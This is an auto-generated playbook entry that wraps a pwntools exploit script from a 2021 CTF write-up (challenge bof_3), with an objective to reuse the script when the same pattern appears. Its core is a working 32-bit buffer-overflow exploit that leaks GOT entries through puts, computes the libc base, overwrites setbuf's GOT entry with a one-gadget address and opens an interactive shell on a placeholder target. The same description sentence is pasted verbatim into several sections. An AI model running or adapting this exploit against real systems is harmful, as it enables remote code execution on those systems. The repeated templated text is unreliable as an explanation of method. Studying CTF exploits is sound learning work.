# working.exploit.bof3

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E1FF7B106373757E`
> Repository: nobodyisnobody/write-ups
> Original path: CyberthreatForceCTF.2021/pwn/bof_3/working.exploit.bof3.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/CyberthreatForceCTF.2021/pwn/bof_3/working.exploit.bof3.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** CyberthreatForceCTF.2021
**Difficulty:** 

## Description

dump some got entries with puts to calculate libc base & identify remote libc (libc6-i386_2.28-10_amd64.so) with https://libc.blukat.me then read 4 bytes in setbuf got entry (write onegadget address instead) & call it via set_buf_plt receive our leak, from puts & calculate libc base

## Concept

dump some got entries with puts to calculate libc base & identify remote libc (libc6-i386_2.28-10_amd64.so) with https://libc.blukat.me then read 4 bytes in setbuf got entry (write onegadget address instead) & call it via set_buf_plt receive our leak, from puts & calculate libc base

## Objective

Use the documented working.exploit.bof3 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit.bof3
- binary_exploitation

## Tools

pwntools

## Phases

### analysis: Review the documented script

dump some got entries with puts to calculate libc base & identify remote libc (libc6-i386_2.28-10_amd64.so) with https://libc.blukat.me then read 4 bytes in setbuf got entry (write onegadget address instead) & call it via set_buf_plt receive our leak, from puts & calculate libc base

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit.bof3

Run the documented working.exploit.bof3 script with challenge-specific values.

```python
from pwn import *

exe = ELF('service')

io = connect('{target_ip}',26213)

gadget1 = 0x080492d3 # pop ebp ; ret

# dump some got entries with puts to calculate libc base & identify remote libc (libc6-i386_2.28-10_amd64.so) with https://libc.blukat.me
# then read 4 bytes in setbuf got entry (write onegadget address instead) & call it via set_buf_plt
payload = p32(0xdeadbeef)*27+p32(0x41414141)+p32(exe.symbols['puts'])+p32(gadget1)+p32(exe.got['read'])+p32(exe.symbols['read'])+p32(exe.symbols['setbuf'])+p32(0)+p32(exe.got['setbuf'])+p32(4)
io.sendlineafter('password: \n', payload)

# receive our leak, from puts & calculate libc base
buff = io.recvuntil('\n', drop=True)
libc_base = u32(buff[0:4]) - 0xe7ea0
print('libc base: '+hex(libc_base))

io.send(p32(libc_base+0x68fcc))	# send onegadget address
io.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `CyberthreatForceCTF.2021/pwn/bof_3/working.exploit.bof3.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/CyberthreatForceCTF.2021/pwn/bof_3/working.exploit.bof3.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
